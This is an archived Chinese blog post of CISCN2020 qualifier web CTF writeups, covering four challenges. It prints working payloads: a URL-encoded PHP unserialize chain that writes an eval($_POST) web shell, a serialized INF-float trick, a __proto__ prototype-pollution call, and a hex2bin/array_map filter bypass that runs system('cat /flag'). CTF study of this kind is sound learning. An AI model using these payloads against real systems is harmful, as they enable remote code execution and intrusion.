---
title: CISCN2020 初赛WEB writeup
author: Jesen
blog_name: Jesen's Blog
blog_url: https://jesen.ddwhm.com/
source_url: https://jesen.ddwhm.com/2020/08/24/ciscncs.html
published_at: '2020-08-24'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Jesen
- Jesen's Blog
- ctf
- writeups
- web
- 渗透
- 渗透测试
- writeup
summary: CISCN2020 初赛WEBwriteupbabyunserialize题目给了源码 经过一番搜索（搜__destruct）找到了image.php jig.php ws.php 查看了一番代码，发现jig.php里面有write函数，综合查看一番，是可以任意写文件的。
  根据代码，写入初始化变量的值： 这样即可让它写...
license: 版权归原作者所有
content_hash: sha256:0dd9bbf359c16930193d4461dc243fb9336cd72d16e269fa1acc98a9265b9837
---

> **原文标题**：CISCN2020 初赛WEB writeup
> **作者 / 博客**：Jesen（[Jesen's Blog](https://jesen.ddwhm.com/)）
> **原文链接**：<https://jesen.ddwhm.com/2020/08/24/ciscncs.html>
> **发布日期**：2020-08-24 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# CISCN2020 初赛WEBwriteup

### **babyunserialize**

题目给了源码

经过一番搜索（搜__destruct）找到了`image.php jig.php ws.php`

查看了一番代码，发现jig.php里面有write函数，综合查看一番，是可以任意写文件的。

根据代码，写入初始化变量的值：

![image-20200824104135895](./images/01.webp)

这样即可让它写到web根目录里面的shell.php中。

然后就是输出url编码的序列号字符串了：

![image-20200824104121782](./images/02.webp)

然后访问:

```js
/?flag=O%3A6%3A%22DB%5CJig%22%3A6%3A%7Bs%3A7%3A%22%00%2A%00uuid%22%3BN%3Bs%3A6%3A%22%00%2A%00dir%22%3Bs%3A2%3A%22.%2F%22%3Bs%3A9%3A%22%00%2A%00format%22%3Bi%3A0%3Bs%3A6%3A%22%00%2A%00log%22%3BN%3Bs%3A7%3A%22%00%2A%00data%22%3Ba%3A1%3A%7Bs%3A9%3A%22shell.php%22%3Ba%3A1%3A%7Bi%3A0%3Bs%3A26%3A%22%3C%3Fphp+eval%28%24_POST%5B%27d%27%5D%29%3B%3F%3E%22%3B%7D%7Ds%3A7%3A%22%00%2A%00lazy%22%3Bb%3A1%3B%7D
```

即可成功getshell

然后通过phpinfo();查看环境变量里面的flag值即可。

![image-20200824104108940](./images/03.webp)

### **easytrick**

直接给了源代码，尝试过让trick1=array(“0”) trick2=array(1)

结果发现在__destruct中把trick1强制转为了字符串，直接变成了string(5) “Array”

后来发现当浮点数过大的时候会变成INF

所以让

```php
$this->trick1 = (float)9e999;
$this->trick2 = (float)9e999;
```

最后得到序列化字符串：

```css
O:5:"trick":2:{s:6:"trick1";d:INF;s:6:"trick2";d:INF;}
```

然后提交即可成功getflag

### **littlegame**

很明显考察原型链污染。

查看源码就不说了

GET访问/SpawnPoint初始化session

查看代码发现使用 set-value，该js允许使用.来设置对应key的value

那么我们可以看到：

```javascript
const Admin = {
    "password1":process.env.p1,
    "password2":process.env.p2,
    "password3":process.env.p3
}
```

那么我们可以通过

```javascript
setFn(req.session.knight, "__proto__.password4", "test");
```

污染Admin这个object的键值对

![image-20200824104400190](./images/04.webp)

然后再：

![image-20200824104408894](./images/05.webp)

顺利得到flag

### **rceme**

直接给了代码，发现payload必须满足{if:xxxx}xxx{end if}格式

对于每一个xxx都会通过danger_key()过滤一下

综合一下还是采用hex2bin配合array_map绕过，把system /catflag都转成hex(array_filter也可以)

最终的payload为

```php
/?a={if:array_map(hex2bin('73797374656d'),[hex2bin('636174202f666c6167')])}xxx{end if}
```

### 另一个

题目忘了，没做出来，后来看了一下，让子进程异常就行了。
